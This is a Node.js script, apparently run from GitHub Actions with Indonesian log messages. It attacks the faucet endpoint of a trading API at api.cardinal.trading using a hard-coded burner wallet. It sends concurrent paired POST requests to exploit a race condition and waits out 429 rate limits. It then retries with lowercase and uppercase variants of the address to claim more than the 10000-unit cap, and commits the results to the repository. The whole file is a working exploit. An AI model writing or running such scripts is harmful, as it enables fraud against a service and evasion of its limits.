
import { writeFileSync } from 'node:fs';
import { execSync } from 'node:child_process';
const API = 'https://api.cardinal.trading';
const BURNER = '0xAD1d3D35E4a8E183FDDa0e5849d23E7886de2478';
const out = { started: new Date().toISOString(), host: 'github-actions', account: BURNER, steps: [] };
const sleep = ms => new Promise(r => setTimeout(r, ms));
function save(push) {
  writeFileSync('results.json', JSON.stringify(out, null, 2));
  if (push) { try { execSync('git config user.email "actions@github.com" && git config user.name "github-actions" && git add results.json && git commit -m "race results [skip ci]" && git push', { stdio: 'inherit' }); } catch (e) { console.log('push gagal:', e.message); } }
}
async function call(label, method, path, body) {
  const startMs = Date.now();
  let status = 0, text = '';
  try {
    const r = await fetch(API + path, { method, headers: body ? { 'content-type': 'application/json' } : {}, body: body ? JSON.stringify(body) : undefined, signal: AbortSignal.timeout(20000) });
    status = r.status; text = await r.text();
  } catch (e) { status = 0; text = 'FETCH_ERROR: ' + (e && e.message || e); }
  const endMs = Date.now();
  const rec = { label, method, path, startMs, startIso: new Date(startMs).toISOString(), endMs, endIso: new Date(endMs).toISOString(), durMs: endMs - startMs, status, body: text };
  out.steps.push(rec); console.log(label, status, text.slice(0, 200)); save(false);
  return rec;
}
async function accounts(label) {
  const r = await call(label, 'GET', '/accounts/' + BURNER);
  let j = null; try { j = JSON.parse(r.body); } catch {}
  const total = j ? parseFloat(j.wallet || '0') + parseFloat(j.vaultBalance || '0') : null;
  return { r, j, total };
}
(async () => {
  const acc0 = await accounts('accounts_before');
  let claimed = !!(acc0.j && acc0.j.faucetClaimed) || (acc0.total > 0);
  if (claimed) { out.raceSkipped = 'faucet sudah claimed / saldo >0 sebelum race'; }
  else {
    for (let pair = 1; pair <= 4; pair++) {
      const [a, b] = await Promise.all([
        call('race_pair' + pair + '_a', 'POST', '/faucet', { trader: BURNER }),
        call('race_pair' + pair + '_b', 'POST', '/faucet', { trader: BURNER }),
      ]);
      const acc = await accounts('accounts_after_pair' + pair);
      out['pair' + pair] = { a: a.status, b: b.status, total: acc.total };
      save(true);
      if (acc.total > 10000.000001) { out.overClaim = true; out.finished = new Date().toISOString(); save(true); return; }
      if (a.status === 429 && b.status === 429) { if (pair < 4) { out['wait_after_pair' + pair] = '1800s'; save(true); await sleep(1800000); } continue; }
      break;
    }
  }
  const accNow = await accounts('accounts_before_double');
  if (accNow.total > 10000.000001) { out.overClaim = true; out.finished = new Date().toISOString(); save(true); return; }
  claimed = !!(accNow.j && accNow.j.faucetClaimed) || (accNow.total > 0);
  if (claimed) {
    await call('double_claim', 'POST', '/faucet', { trader: BURNER });
    const accD = await accounts('accounts_after_double');
    save(true);
    if (accD.total > 10000.000001) { out.overClaim = true; out.finished = new Date().toISOString(); save(true); return; }
    await call('case_lower', 'POST', '/faucet', { trader: BURNER.toLowerCase() });
    const accL = await accounts('accounts_after_case_lower');
    save(true);
    if (accL.total > 10000.000001) { out.overClaim = true; out.finished = new Date().toISOString(); save(true); return; }
    await call('case_upper', 'POST', '/faucet', { trader: '0x' + BURNER.slice(2).toUpperCase() });
    const accU = await accounts('accounts_final');
    out.finalTotal = accU.total;
    if (accU.total > 10000.000001) out.overClaim = true;
  } else {
    out.note = 'belum claimed setelah semua pasangan (grants habis / 429)';
    out.finalTotal = accNow.total;
  }
  out.finished = new Date().toISOString();
  save(true);
})().catch(e => { out.fatal = String(e && e.stack || e); out.finished = new Date().toISOString(); save(true); process.exit(1); });
